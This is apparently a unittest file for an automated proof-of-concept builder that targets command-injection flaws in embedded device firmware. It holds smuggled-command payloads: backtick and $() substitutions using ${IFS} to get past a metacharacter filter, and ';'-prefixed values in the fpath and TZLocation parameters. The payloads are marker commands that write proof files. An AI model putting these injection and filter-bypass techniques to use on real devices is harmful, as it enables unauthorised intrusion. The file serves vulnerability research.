"""Tests for multipart upload filename request construction."""
import unittest
import urllib.parse

from mango.dynamic import poc_build


class TestUploadMultipart(unittest.TestCase):
    def _chain(self, missing=("$", "`")):
        return {
            "function": "sub_419930",
            "address": "0x419930",
            "source_api": "multipart_filename",
            "source_param": "filename",
            "sink": "system",
            "sink_category": "ci",
            "sink_args": "_exec_cmd system",
            "via": "(const char *)(a1 + 0x5D9)",
            "guard": "strpbrk(v21, \";&| ><\")",
            "guard_bypass": {"missing_chars": list(missing)},
        }

    def test_channel_is_multipart(self):
        self.assertEqual(poc_build.channel_of(self._chain()), ("multipart", "filename"))

    def test_builds_multipart_with_backtick_ifs_payload(self):
        chain = self._chain()
        reqs = poc_build.build_requests(
            chain, endpoint={"uri": "/flupl/nodered", "params": []},
            cmd="touch flag_dyn", port=80)
        self.assertGreaterEqual(len(reqs), 1)
        for req in reqs:
            self.assertEqual(req["method"], "POST")
            self.assertEqual(req["path"], "/flupl/nodered")
            self.assertTrue(req["headers"]["Content-Type"].startswith("multipart/form-data; boundary="))
            self.assertIn('name="module"', req["body"])
            self.assertIn('filename="', req["body"])
            self.assertNotIn(" ", req["value"])
            self.assertNotIn("/", req["value"])
            self.assertIn("${IFS}", req["value"])
            self.assertEqual(req["headers"]["Content-Length"], str(len(req["body"].encode("utf-8"))))
        self.assertTrue(any("`touch${IFS}flag_dyn`" in r["value"] for r in reqs))
        self.assertTrue(any("$(touch${IFS}flag_dyn)" in r["value"] for r in reqs))

    def test_complete_mask_produces_no_payload(self):
        # A complete filter has no missing metachar; the upload chain should
        # not be sent automatically.
        reqs = poc_build.build_requests(
            self._chain(missing=()), endpoint={"uri": "/flupl/nodered", "params": []},
            cmd="touch flag_dyn")
        self.assertEqual(reqs, [])


class TestFpathActionParam(unittest.TestCase):
    def _chain(self):
        return {"function": "sub_41B470", "address": "0x41b470",
                "source_api": "action_parameter", "source_param": "fpath",
                "sink": "system", "sink_category": "ci", "via": "v37"}

    def test_fpath_request_shape(self):
        reqs = poc_build.build_requests(
            self._chain(), endpoint={"uri": "/flupl/self", "params": ["fpath"]},
            cmd="echo R32_DYN_OK > /tmp/www3/r32_dyn_proof")
        self.assertEqual(len(reqs), 1)
        req = reqs[0]
        self.assertEqual(req["method"], "GET")
        parsed = urllib.parse.urlsplit(req["path"])
        self.assertEqual(parsed.path, "/flupl/self")
        q = urllib.parse.parse_qs(parsed.query)
        self.assertEqual(q["rd"], ["/"])
        self.assertEqual(q["query_type"], ["edit"])
        self.assertEqual(q["fcontent"], ["x"])
        fpath = q["fpath"][0]
        self.assertTrue(fpath.startswith("x;"))
        self.assertNotIn("/", fpath)  # literal / would break pre-sink fopen
        self.assertIn("$(printf ", fpath)
        self.assertIn("www3", fpath)
        self.assertEqual(req["headers"]["API-ACTION"], "self")
        self.assertRegex(req["headers"]["API-AUTH"], r"^[0-9A-F]{64} \d+$")

    def test_other_action_param_not_guessed(self):
        chain = {"function": "sub_45EFE0", "source_api": "action_parameter",
                 "source_param": "TZLocation", "sink": "system",
                 "sink_category": "ci"}
        self.assertEqual(poc_build.build_requests(
            chain, endpoint={"uri": "/foo", "params": []}, cmd="id"), [])


class TestSetTimeSettingsActionParam(unittest.TestCase):
    def test_tzlocation_soap_request_shape(self):
        chain = {"function": "sub_45EFE0", "address": "0x45efe0",
                 "source_api": "action_parameter", "source_param": "TZLocation",
                 "sink": "system", "sink_category": "ci", "via": "v5"}
        reqs = poc_build.build_requests(
            chain, endpoint={"uri": "/DHMAPI/", "params": ["TZLocation"]},
            cmd="echo R32_TZ_DYN_OK > /tmp/www3/r32_tz_dynproof.txt")
        self.assertEqual(len(reqs), 1)
        req = reqs[0]
        self.assertEqual(req["method"], "POST")
        self.assertEqual(req["path"], "/DHMAPI/")
        self.assertEqual(req["headers"]["API-ACTION"], "SetTimeSettings")
        self.assertRegex(req["headers"]["API-AUTH"], r"^[0-9A-F]{64} \d+$")
        self.assertIn("<TZLocation>x;echo R32_TZ_DYN_OK > /tmp/www3/r32_tz_dynproof.txt</TZLocation>", req["body"])
        self.assertIn("<NTP>true</NTP>", req["body"])


if __name__ == "__main__":
    unittest.main()
